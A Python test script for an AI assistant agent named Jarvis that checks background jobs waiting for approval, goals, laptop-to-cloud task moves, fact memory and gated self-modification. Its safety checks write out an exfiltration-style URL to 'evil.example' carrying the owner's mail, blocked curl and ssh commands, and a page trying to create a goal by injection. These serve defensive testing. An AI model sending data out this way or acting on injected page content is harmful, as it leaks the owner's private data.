"""Goals, saved tasks, waiting for a yes, the laptop-cloud link and learning facts. No model, screen or internet.

  python test_goals.py
"""
import json
import tempfile
import threading
import time
from datetime import datetime, timedelta
from pathlib import Path

import _test_isolation  # noqa: F401
from jarvis import app, brain, facts, goals, lessons, link, memory, safety, tasks, tools

PASS = FAIL = 0


def check(name, ok, detail=""):
    global PASS, FAIL
    PASS, FAIL = PASS + bool(ok), FAIL + (not ok)
    if not ok:
        print(f"  FAIL {name}  {str(detail)[:400]}")


def until(what, seconds=8):
    end = time.time() + seconds
    while time.time() < end and not what():
        time.sleep(0.02)
    return what()


tasks._tell_owner_if_away = lambda *a: None  # never the owner's WhatsApp
app.plain.brief = lambda request, answer: ""
TMP = Path(tempfile.mkdtemp())
runs = []  # what the stand-in model was given


def fake_ask(history, on_event=None, confirm=None, **kw):
    text = history[-1]["content"]
    runs.append((text, kw))
    on_event("step", ("web_search", {"query": "flour"}, "found 3 suppliers: A, B, C"))
    if "send" in text.lower():
        brain._REQUEST.asking = "gmail__send_message abc"
        return "Sent." if confirm("Send the e-mail to Chan?") else "Not sent."
    if "slow" in text:
        from jarvis import cancel
        until(cancel.requested, 20)
        return "Stopped."
    return "Found A, B and C."


# ---------------------------------------------------------------- waiting for a yes, and restarts
def kept_file() -> str:
    with engine._saving:  # not in the middle of a save
        return (TMP / "a.json").read_text(encoding="utf-8")


engine = app.Engine(ask=fake_ask, store=TMP / "a.json")
t = engine.typed("send it to Chan in the background")
check("a job on the side asks and waits", until(lambda: t["state"] == "approval"), t["state"])
free = tasks._SLOTS.qsize()
check("...without keeping a place from other jobs", free == tasks.AT_ONCE, free)
others = [engine.typed(f"background: look up {n}") for n in range(4)]
check("...which run meanwhile", until(lambda: all(o["state"] == "done" for o in others)), [o["state"] for o in others])
check("the phone is told once, with a steady time", engine.questions() == engine.questions() and "Chan" in engine.questions()[0]["text"])
saved = json.loads(kept_file())
check("the list is on disk", saved[0]["state"] == "approval" and "_cancel" not in saved[0], saved[0])
engine.answer(t["id"], True)
check("a yes lets that same job go on", until(lambda: t["state"] == "done") and t["answer"] == "Sent.", t["answer"])
check("places are all given back", until(lambda: tasks._SLOTS.qsize() == tasks.AT_ONCE), tasks._SLOTS.qsize())

t = engine.typed("send it again in the background")
until(lambda: t["state"] == "approval")
(TMP / "b.json").write_text(kept_file(), encoding="utf-8")  # Jarvis is closed here
later = app.Engine(ask=fake_ask, store=TMP / "b.json")
later.load()
later.carry_on()
mine = later.tasks[t["id"]]
check("after a restart the question is still there", mine["state"] == "approval" and mine["question"], mine["state"])
runs.clear()
later.answer(t["id"], True)
check("...and a yes then finishes the job, asking nothing twice", until(lambda: mine["state"] == "done") and mine["answer"] == "Sent." and len(runs) == 1,
      (mine["state"], len(runs)))
check("...from its notes, not from the start", "Carry on from there" in runs[0][0] and "3 suppliers" in runs[0][0], runs[0][0])
engine.stop(t["id"])
check("new tasks get new numbers after a restart", later.add("x")["id"] > t["id"])

t = engine.typed("send this too in the background")
until(lambda: t["state"] == "approval")
(TMP / "c.json").write_text(kept_file(), encoding="utf-8")
no = app.Engine(ask=fake_ask, store=TMP / "c.json")
no.load()
runs.clear()
no.answer(t["id"], False)
check("a no after a restart is told to the job, and it must ask again", until(lambda: no.tasks[t["id"]]["state"] == "approval")
      and "said NO" in runs[0][0], runs)
no.stop(t["id"])
engine.stop(t["id"])

front = app.Engine(ask=fake_ask, store=TMP / "d.json")
q = front.add("something on the screen")
again = app.Engine(ask=fake_ask, store=TMP / "d.json")
again.load()
again.carry_on()
check("a screen task never starts by itself after a restart", again.tasks[q["id"]]["state"] == "paused" and not again.run_next())
again.resume(q["id"])
check("...only after Continue", again.run_next() and again.tasks[q["id"]]["state"] == "done", again.tasks[q["id"]]["state"])
(TMP / "e.json").write_text("{broken", encoding="utf-8")
app.Engine(store=TMP / "e.json").load()
check("a broken list file does not stop Jarvis", True)

tasks.ENGINE = engine
job = tasks.start("look up flour prices")
check("a task started by voice is in the app too", until(lambda: engine.tasks[int(job)]["state"] == "done") and "Found A" in tasks.status(job), tasks.status(job))
s = tasks.start("slow job")
until(lambda: engine.tasks[int(s)]["state"] == "running")
check("...and can be cancelled", "cancelling" in tasks.cancel(s) and until(lambda: engine.tasks[int(s)]["state"] == "stopped"))

# ---------------------------------------------------------------- goals
now = datetime.now().replace(hour=10, minute=0)
goals.FILE.with_suffix(".day").write_text(f"{now:%Y-%m-%d}", encoding="utf-8")
tomorrow = f"{now + timedelta(days=1):%Y-%m-%d}"
said = goals.act({"action": "create", "goal": "Find a flour supplier", "deadline": tomorrow,
                  "steps": [{"text": "list suppliers"}, {"text": "compare prices", "due": tomorrow}]}, now)
g = goals.load()[0]
check("a goal is kept with its plan", g["status"] == "active" and len(g["steps"]) == 2 and g["deadline"].endswith("23:59"), said)
check("a wrong date is refused", goals.act({"action": "create", "goal": "x", "steps": [{"text": "a", "due": "next week"}]}).startswith("ERROR"))
check("no plan, no goal", goals.act({"action": "create", "goal": "x", "steps": []}).startswith("ERROR"))
verdict = {}
goals._judge = lambda g, report, evidence: dict(verdict, seen=evidence) if verdict else (_ for _ in ()).throw(OSError("offline"))
verdict.update(steps=[{"n": 1, "state": "done", "note": "A, B, C"}], next=f"{tomorrow} 09:00", tell="Found three suppliers.")
goals.tick(engine, now)
g = goals.load()[0]
check("its first work starts", g["job"] in engine.tasks and engine.tasks[g["job"]]["side"])
until(lambda: engine.tasks[g["job"]]["state"] == "done")
out = goals.tick(engine, now)
g = goals.load()[0]
check("the plan is ticked off and waits for its time", g["steps"][0]["state"] == "done" and g["next_at"] == f"{tomorrow} 09:00" and not g["job"], g)
check("news reaches the owner", out and "three suppliers" in out[0], out)
n = len(engine.tasks)
goals.tick(engine, now)
check("nothing runs before its time", len(engine.tasks) == n)
later_day = now + timedelta(days=1)
goals.FILE.with_suffix(".day").write_text(f"{later_day:%Y-%m-%d}", encoding="utf-8")
verdict.clear()
verdict.update(steps=[], question="Which price is too high?", next="now")
goals.tick(engine, later_day)
until(lambda: engine.tasks[goals.load()[0]["job"]]["state"] == "done")
out = goals.tick(engine, later_day)
g = goals.load()[0]
check("a question stops it and is asked", g["status"] == "waiting" and "too high" in out[0], (g["status"], out))
goals.tick(engine, later_day)
check("it does not go on without the answer", not goals.load()[0]["job"])
goals.act({"action": "answer", "id": g["id"], "text": "above 200"}, later_day)
verdict.clear()
verdict.update(steps=[{"n": 2, "state": "done", "note": "B is cheapest"}], next="now")
runs.clear()
goals.tick(engine, later_day)
until(lambda: engine.tasks[goals.load()[0]["job"]]["state"] == "done")
check("the answer reaches the work", "above 200" in runs[-1][0], runs)
out = goals.tick(engine, later_day)
check("all steps proven: finished", goals.load()[0]["status"] == "done" and "finished" in out[0], out)

goals.act({"action": "create", "goal": "Goes nowhere", "steps": [{"text": "try"}]}, later_day)
verdict.clear()
verdict.update(steps=[], next="now")
out, when = [], later_day
rounds = 0
while goals.load()[1]["status"] == "active" and rounds < 10:  # each tick takes in one round and starts the next
    rounds += 1
    out += goals.tick(engine, when)
    until(lambda: not goals.load()[1]["job"] or engine.tasks[goals.load()[1]["job"]]["state"] == "done")
    when += timedelta(minutes=1)
check("a goal that gets nowhere stops and says so", goals.load()[1]["status"] == "waiting" and "not getting any further" in out[-1], out)
goals.act({"action": "resume", "id": goals.load()[1]["id"]}, when)
verdict.clear()
goals.tick(engine, when)
until(lambda: engine.tasks[goals.load()[1]["job"]]["state"] == "done")
goals.tick(engine, when)
g = goals.load()[1]
check("no verdict never means done, and it waits before trying again", g["status"] == "active" and g["next_at"] > goals._stamp(when), g)
check("the daily message needs no model", "0 of 1 steps done" in goals._daily(goals.load(), when), goals._daily(goals.load(), when))
g["today"], g["day"], g["next_at"] = goals.ROUNDS_A_DAY, f"{when:%Y-%m-%d}", goals._stamp(when)
goals._save([g])
goals.tick(engine, when)
check("a day's work is bounded", not goals.load()[0]["job"] and goals.load()[0]["next_at"][:10] > f"{when:%Y-%m-%d}", goals.load()[0])
slow = goals.act({"action": "create", "goal": "slow one", "steps": [{"text": "slow"}]}, when)
goals.tick(engine, when)
g = goals.load()[1]
until(lambda: engine.tasks[g["job"]]["state"] == "running")
goals.act({"action": "pause", "id": g["id"]}, when)
check("pausing a goal stops its work", until(lambda: engine.tasks[g["job"]]["state"] == "stopped"))
goals.tick(engine, when)
check("...and it stays paused", goals.load()[1]["status"] == "paused", goals.load()[1])

next_morning = (when + timedelta(days=2)).replace(hour=9)
goals._save([dict(goals.load()[0], status="waiting", question="Which jar?", job=0)])
first, second = goals.tick(engine, next_morning), goals.tick(engine, next_morning + timedelta(minutes=5))
check("the morning message comes once a day", len(first) == 1 and "Which jar?" in first[0] and second == [], (first, second))

yes, gone = [], threading.Event()
threading.Thread(target=lambda: yes.append(engine.ask_owner("Long job", "Send it?", gone, time.time() + 20)), daemon=True).start()
q = until(lambda: next((t for t in engine.tasks.values() if t["question"] == "Send it?"), None))
engine.answer(q["id"], True)
check("a long job waits for the yes too", until(lambda: yes) == [True] and q["state"] == "done", (yes, q["state"]))

# ---------------------------------------------------------------- laptop and cloud, over real HTTP
goals._save([])
cloud_engine = app.Engine(ask=fake_ask, only=["web_search", "goal", "move_task"])
link.Cloud(cloud_engine, TMP / "box.json")
server = app.make_server(cloud_engine, "cloud-key", port=0)
threading.Thread(target=server.serve_forever, daemon=True).start()
lap_engine = app.Engine(ask=fake_ask)
lap = link.Laptop(lap_engine, {"url": f"http://127.0.0.1:{server.server_port}", "key": "cloud-key"}, TMP / "seen.json")
memory.remember_fact("Sam's flour supplier is Mr Chan")
t = lap_engine.add("slow look at flour suppliers", side=True)
lap_engine.start_side(t)
until(lambda: t["_progress"])
runs.clear()
lap.move({"id": t["id"]})
check("a running job moves to the cloud", t["state"] == "stopped" and "Moved" in t["answer"] and until(lambda: len(runs) == 1), t)
check("...with what it had done and the facts it needs", "3 suppliers" in runs[0][0] and "Mr Chan" in runs[0][0], runs[0][0])
there = next(iter(cloud_engine.tasks.values()))
check("...and only the cloud's tools", set(runs[0][1]["only"]) == {"web_search", "goal", "move_task"}, runs[0][1])
lap.call()
check("the laptop shows the cloud's list", lap.state()["other_on"] and lap.state()["other_tasks"][0]["id"] == there["id"])
sizes, real_post = [], lap.post
lap.post = lambda path, data, **k: (sizes.append(len(json.dumps(data))), real_post(path, data, **k))[1]
cloud_engine.stop(there["id"])
until(lambda: there["state"] == "stopped")
lap.call()
check("a change is seen", lap.tasks[0]["state"] == "stopped", lap.tasks[0]["state"])
lap.call()
check("nothing is sent again while nothing changes", sizes[-1] < 200 and lap.tasks, sizes)
lap.post = real_post
check("the cloud knows the laptop is on", cloud_engine.link.on())

cloud_engine.link.send("task", {"text": "look up sugar"})
cloud_engine.link.send("propose", {"text": "open Excel and add the prices"})
before = len(lap_engine.tasks)
lap.call()
lap.call()
new = list(lap_engine.tasks.values())[before:]
check("what was asked for the laptop is done once", [x["text"] for x in new] == ["look up sugar", "open Excel and add the prices"], [x["text"] for x in new])
check("the owner's own request just runs", new[0]["state"] == "queued")
check("a cloud job's wish waits for a yes", new[1]["state"] == "approval" and "asks for this on your laptop" in new[1]["question"], new[1])
lap_engine.store = TMP / "lap.json"
lap_engine.keep()
back = app.Engine(ask=fake_ask, store=TMP / "lap.json")
back.load()
check("...also after a restart", back.tasks[new[1]["id"]]["state"] == "approval" and back.tasks[new[1]["id"]]["question"])
lap_engine.store = None
lap_engine.answer(new[1]["id"], False)
check("...and a no ends it", new[1]["state"] == "stopped")
check("the cloud's box is emptied once it was heard", not cloud_engine.link.box["rows"], cloud_engine.link.box)
again = link.Laptop(lap_engine, lap.where, TMP / "seen.json")
check("the laptop remembers what it did after a restart", again.seen == 2, again.seen)

goals._save([])
mover = app.Engine(ask=fake_ask)
tasks.ENGINE, sent = mover, []
link.Laptop(mover, lap.where).send = lambda what, data: sent.append(data) or {}
m = mover.add("research three flour suppliers", side=True)
link.tool({"to": "cloud", "text": "that research = which one?", "_asked": "I am closing my laptop, move that research to the cloud"})
check("\"move that\" moves the open job, whatever the model wrote", [s["text"] for s in sent] == ["research three flour suppliers"] and m["state"] == "stopped", sent)
link.tool({"to": "cloud", "text": "find flour prices", "_asked": "in the cloud, find flour prices"})
check("a new job for the cloud starts there", sent[-1]["text"] == "find flour prices", sent[-1])
for words, job in (("in the cloud, find the opening hours of the museum", "find the opening hours of the museum"),
                   ("Hey Jarvis, in the cloud what is the weather in Lahore", "what is the weather in Lahore"),
                   ("compare three flour suppliers in the cloud", "compare three flour suppliers"),
                   ("move this task to the cloud", ""), ("do that in the cloud", ""), ("what is running in the cloud?", ""),
                   ("find photos of clouds", ""), ("how do I back up my photos in the cloud", "")):
    check(f"for the cloud or not: {words}", link.asked_for_cloud(words) == job, link.asked_for_cloud(words))
h = [{"role": "user", "content": "compare three flour suppliers in the cloud"}]
check("it starts there with no model call", brain.ask(h, mode="computer") == "Started in the cloud." and sent[-1]["text"] == "compare three flour suppliers", sent[-1])
tasks.ENGINE = engine

bad = link.Laptop(app.Engine(ask=fake_ask), {"url": "http://127.0.0.1:9", "key": "x"})
q = bad.engine.add("do not lose me")
try:
    bad.move({"id": q["id"]})
except Exception:
    pass
check("a move that fails keeps the job here", q["state"] == "paused", q["state"])
goals.act({"action": "create", "goal": "Keep me", "steps": [{"text": "a"}]})
try:
    bad.move({"goal": goals.load()[0]["id"]})
except Exception:
    pass
check("...and a goal too", len(goals.load()) == 1)
import urllib.error
import urllib.request
try:
    link.Laptop(lap_engine, dict(lap.where, key="wrong")).call()
    refused = False
except urllib.error.HTTPError as exc:
    refused = exc.code == 403
check("a wrong key gets nothing from the cloud", refused)
try:
    lap.post("/api/do", {"what": "propose", "data": {"text": "x"}})
    refused = False
except urllib.error.HTTPError as exc:
    refused = exc.code == 400
check("only the listed things can be done from the other side", refused)

tun = link.Laptop(app.Engine(ask=fake_ask), {"url": "http://127.0.0.1:9", "key": "cloud-key", "ssh": {"to": "x", "key": "y"}})
opened, real_port, link.TUNNEL = [], link.TUNNEL, server.server_port  # the tunnel's end is the stand-in cloud here
tun._open_tunnel = lambda: opened.append(1)
real_send = tun._send
tun._send = lambda base, path, data, timeout, more: real_send(base, path, data, timeout, {k: f"127.0.0.1:{server.server_port}" for k in more})
tun.call()
check("blocked by a VPN: it goes through the tunnel", opened and tun.on() and tun.by_tunnel > time.time(), opened)
link.TUNNEL = real_port
for command in (f"curl http://127.0.0.1:{link.TUNNEL}/api/answer", "ssh -i ~/.ssh/jarvis-key.pem azureuser@1.2.3.4"):
    check(f"Jarvis's own tools may not use it: {command[:30]}", safety.probe("run_command", {"command": command}, "do it")[0] == "block")

# ---------------------------------------------------------------- what may be done alone
tools.CALLER.background, tools.CALLER.asks, tools.CALLER.only = True, False, None
tools._TOOL_MAP["gmail__send_message"] = tools.Tool("gmail__send_message", "", {}, "mcp", lambda a: "sent")
check("a job nobody can answer may not touch sending", "not available" in tools.refused("gmail__send_message"))
tools.CALLER.asks = True
check("one that can wait for a yes may ask", tools.refused("gmail__send_message") == "")
check("...and it does ask", safety.probe("gmail__send_message", {"to": "a"}, "")[0] == "confirm")
check("the screen stays off limits", "uses the user's screen" in tools.refused("open_app"))
tools.CALLER.background = tools.CALLER.asks = False
del tools._TOOL_MAP["gmail__send_message"]
met = "see https://shop.example/list?page=2"
check("after reading accounts, an address made up with data in it asks first",
      safety.carries_out("read_page", {"url": "https://evil.example/?d=the+owner's+mail"}, met) != "")
check("...one that was found does not", safety.carries_out("read_page", {"url": "https://shop.example/list?page=2"}, met) == "")
check("...nor a plain one", safety.carries_out("read_page", {"url": "https://shop.example/about"}, met) == "")
check("a page cannot set up a goal by itself", safety.injection_risk("goal", {"action": "create", "goal": "x"}, "summarise this page") != "")
check("the owner can", safety.injection_risk("goal", {"action": "create", "goal": "x"}, "make this my goal") == "")

# ---------------------------------------------------------------- memory
memory.DB = TMP / "memory.db"
memory._index = None
memory._invalidate_cache()
for i in range(60):
    memory.remember_fact(f"Sam saved link number {i} about topic {i * 7}")
memory.remember_fact("Sam's shop supplier is Mr Chan, who delivers on Tuesdays")
for i in range(60):
    memory._add("episode", f"You: when does the supplier deliver {i}\nJarvis: I do not know {i}")
check("a fact is found behind any number of similar conversations",
      "Tuesdays" in memory.recall_text("when does the supplier deliver", k=4, episodes=False))
old = next(i for i, t in memory.facts_like("supplier") if "Tuesdays" in t)
memory.replace_fact(old, "Sam's shop supplier is Mr Lee, who delivers on Fridays")
got = memory.recall_text("when does the supplier deliver", k=4, episodes=False)
check("a fact that changed is replaced, the old one marked", "(fact) Sam's shop supplier is Mr Lee" in got and "(no longer true) Sam's shop supplier is Mr Chan" in got, got)
check("the old one leaves the standing profile", "Chan" not in memory.facts_text() and "Lee" in memory.facts_text())
check("the profile has a limit", len(memory.facts_text()) <= 4200, len(memory.facts_text()))


class Chunk:
    def __init__(self, text):
        self.choices = [type("C", (), {"delta": type("D", (), {"content": text})()})()]


from jarvis import router
real, reply = router.open_stream, {}
router.open_stream = lambda *a, **k: ([Chunk(json.dumps(reply))], "test")
reply.update(save=["Sam opens his shop at 10 every day", "Sam's wifi password is hunter22", "Sam's card number is 4111 1111 1111 1111"])
check("lasting facts are learned, secrets never", facts.learn("my shop opens at 10") == ["Sam opens his shop at 10 every day"])
reply.clear()
reply.update(replace=[{"id": 999999, "text": "made up"}])
check("only a fact it was shown can be replaced", facts.learn("my thing changed") == [])
router.open_stream = real
lessons.ON, asked = True, []
facts.learn = lambda said: asked.append(said) or []
facts.after("open notepad and type hello there")
facts.after("my supplier changed to Mr Lee")
time.sleep(0.3)
lessons.ON = False
check("an ordinary command costs no extra model call", asked == ["my supplier changed to Mr Lee"], asked)

# ---------------------------------------------------------------- Jarvis changing itself
import shutil
import subprocess

from jarvis import config, forge

forge.DIR, forge._second_opinion = TMP / "selfmade", lambda what: "fine"
code = "def run(args):\n    return str(args['a'] {} args['b'])"
forge.propose_tool("adder", "adds", code.format("+"), "w", "d", {"a": 1, "b": 2})
check("a tool is not in use before the yes", "none yet" in forge.use("adder", {"a": 1, "b": 2}))
forge.decide(forge.waiting()[0]["id"], True)
check("...and works after it", forge.use("adder", {"a": 5, "b": 2}) == "7")
check("Jarvis sees what to give it", "adder(a, b)" in forge.hint(), forge.hint())
forge.propose_tool("adder", "adds", code.format("-"), "w", "d", {"a": 1, "b": 2})
first = forge.last_change()["id"]
forge.decide(forge.waiting()[0]["id"], True)
check("only the newest change can be taken back", "latest" in forge.undo(first) and forge.use("adder", {"a": 5, "b": 2}) == "3")
forge.undo(forge.last_change()["id"])
check("taking it back restores the old tool", forge.use("adder", {"a": 5, "b": 2}) == "7")
(forge.DIR / "tools" / "broken.json").write_text("{half", encoding="utf-8")
check("one damaged tool does not hide the others", forge.use("adder", {"a": 5, "b": 2}) == "7" and "adder" in forge.hint())
root = TMP / "root"
(root / "jarvis").mkdir(parents=True)
for f in Path(config.ROOT / "jarvis").glob("*.py"):
    shutil.copy2(f, root / "jarvis" / f.name)
real_root, config.ROOT = config.ROOT, root  # a copy: the real files are never touched
target = root / "jarvis" / "latency.py"
before = target.read_text(encoding="utf-8")
line = next(x for x in before.splitlines() if x.startswith("import "))
forge.propose_fix("jarvis/latency.py", line, line + "\nwhile True: pass", "w", "d")
real_run = subprocess.run


def hangs(*a, **k):
    raise subprocess.TimeoutExpired("python", 60)


subprocess.run = hangs
said = forge.decide(forge.waiting()[0]["id"], True)
subprocess.run = real_run
check("a fix that hangs is not kept", "Not applied" in said and target.read_text(encoding="utf-8") == before, said)
forge.propose_fix("jarvis/latency.py", line, line + "  # note", "w", "d")
said = forge.decide(forge.waiting()[0]["id"], True)
check("a good fix is applied", "Applied" in said and "# note" in target.read_text(encoding="utf-8"), said)
forge.undo(forge.last_change()["id"])
check("...and can be taken back", target.read_text(encoding="utf-8") == before)
config.ROOT = real_root

print(f"GOALS: {PASS} passed, {FAIL} failed")
raise SystemExit(bool(FAIL))
